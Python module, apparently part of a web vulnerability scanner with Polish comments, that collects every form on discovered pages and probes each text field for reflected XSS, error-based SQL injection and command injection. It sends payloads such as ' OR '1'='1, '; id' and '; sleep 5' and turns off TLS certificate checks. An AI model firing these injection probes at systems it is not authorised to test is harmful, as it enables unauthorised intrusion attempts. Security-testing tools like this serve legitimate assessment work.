from urllib.parse import urljoin
import requests
from bs4 import BeautifulSoup
import warnings
import time

warnings.filterwarnings('ignore', message='Unverified HTTPS request')

# --- Payloady (wszystkie NIENISZCZACE) ---
XSS_MARKER  = "xss7331"
XSS_PAYLOAD = f'{XSS_MARKER}<svg/onload=1>'

SQLI_PAYLOADS = ["'", "' OR '1'='1"]
SQL_ERRORS = [
    "sql syntax", "mysql_fetch", "mysqli", "you have an error in your sql",
    "ora-0", "oracle error", "sqlite", "unclosed quotation",
    "pg_query", "postgresql", "sqlstate", "warning: mysql",
]

CMDI_MARKER_PAYLOADS = ["; id", "| id", "`id`"]
CMDI_SLEEP = 5
CMDI_TIME_PAYLOADS = [f"; sleep {CMDI_SLEEP}", f"| sleep {CMDI_SLEEP}", f"`sleep {CMDI_SLEEP}`"]


def extract_all_forms(url, session):
    """Zwraca WSZYSTKIE formularze na stronie (nie tylko logowanie)."""
    try:
        response = session.get(url, timeout=5, verify=False, allow_redirects=True)
    except Exception:
        return []

    soup = BeautifulSoup(response.text, 'html.parser')
    forms = []
    for form in soup.find_all('form'):
        method = (form.get('method') or 'get').lower()
        action = form.get('action')
        action = urljoin(response.url, action) if action else response.url

        inputs = []
        for tag in form.find_all(['input', 'textarea']):
            name = tag.get('name')
            if not name:
                continue
            itype = tag.get('type', 'text') if tag.name == 'input' else 'textarea'
            inputs.append({"name": name, "type": itype, "value": tag.get('value', '')})

        inject_fields = [i['name'] for i in inputs
                         if i['type'] in ('text', 'search', 'email', 'url', 'textarea', 'password')]
        if inject_fields:
            forms.append({"method": method, "action": action,
                          "inputs": inputs, "inject_fields": inject_fields})
    return forms


def _build_payload(inputs, target_field, injection):
    """target_field dostaje payload, reszta pol - wartosc domyslna lub 'test'."""
    data = {}
    for inp in inputs:
        if inp['name'] == target_field:
            data[inp['name']] = injection
        else:
            data[inp['name']] = inp['value'] or "test"
    return data


def _send(session, method, action, data):
    if method == 'post':
        return session.post(action, data=data, timeout=15, verify=False, allow_redirects=True)
    return session.get(action, params=data, timeout=15, verify=False, allow_redirects=True)


def _record(results, vtype, url, action, field, method, payload, evidence, verbose):
    results["vulnerabilities"].append({
        "type": vtype, "url": url, "form_action": action,
        "field": field, "method": method.upper(),
        "payload": payload, "evidence": evidence,
    })
    if verbose:
        print(f"[+++] {vtype} | pole '{field}' @ {action} | payload: {payload}")


def run_injection_tests(fuzz_results, verbose=False, save_all=False):
    if not fuzz_results or not fuzz_results.get("discovered_paths"):
        return None

    results = {"ip": fuzz_results.get("ip"), "vulnerabilities": []}
    tested_actions = set()

    if verbose:
        print("\n[INJECTION TESTS - XSS / SQLi / CMDi]")
        print("-" * 60)

    for path_data in fuzz_results.get("discovered_paths", []):
        session = requests.Session()
        for form in extract_all_forms(path_data['url'], session):
            if form['action'] in tested_actions:   # nie testuj tego samego action dwa razy
                continue
            tested_actions.add(form['action'])
            method, action = form['method'], form['action']

            for field in form['inject_fields']:
                # --- XSS (odbicie markera bez kodowania) ---
                try:
                    resp = _send(session, method, action,
                                 _build_payload(form['inputs'], field, XSS_PAYLOAD))
                    if XSS_PAYLOAD in resp.text:
                        _record(results, "XSS", path_data['url'], action, field, method,
                                XSS_PAYLOAD, "Payload odbity bez kodowania HTML", verbose)
                except Exception:
                    pass

                # --- SQLi (error-based) ---
                for p in SQLI_PAYLOADS:
                    try:
                        resp = _send(session, method, action,
                                     _build_payload(form['inputs'], field, p))
                        low = resp.text.lower()
                        hit = next((e for e in SQL_ERRORS if e in low), None)
                        if hit:
                            _record(results, "SQLi", path_data['url'], action, field, method,
                                    p, f"Blad bazy w odpowiedzi: '{hit}'", verbose)
                            break
                    except Exception:
                        pass

                # --- CMDi (marker 'id') ---
                found_cmdi = False
                for p in CMDI_MARKER_PAYLOADS:
                    try:
                        resp = _send(session, method, action,
                                     _build_payload(form['inputs'], field, p))
                        if "uid=" in resp.text and "gid=" in resp.text:
                            _record(results, "CMDi", path_data['url'], action, field, method,
                                    p, "Wynik polecenia 'id' (uid=...) w odpowiedzi", verbose)
                            found_cmdi = True
                            break
                    except Exception:
                        pass

                # --- CMDi (time-based) tylko jesli marker nie zadzialal ---
                if not found_cmdi:
                    for p in CMDI_TIME_PAYLOADS:
                        try:
                            start = time.time()
                            _send(session, method, action,
                                  _build_payload(form['inputs'], field, p))
                            elapsed = time.time() - start
                            if elapsed >= CMDI_SLEEP - 0.5:
                                _record(results, "CMDi", path_data['url'], action, field, method,
                                        p, f"Opoznienie {elapsed:.1f}s (wstrzyknieto sleep {CMDI_SLEEP})", verbose)
                                break
                        except requests.exceptions.ReadTimeout:
                            _record(results, "CMDi", path_data['url'], action, field, method,
                                    p, "Timeout odpowiedzi (prawdopodobny sleep)", verbose)
                            break
                        except Exception:
                            pass

    if verbose:
        print("-" * 60)
    return results
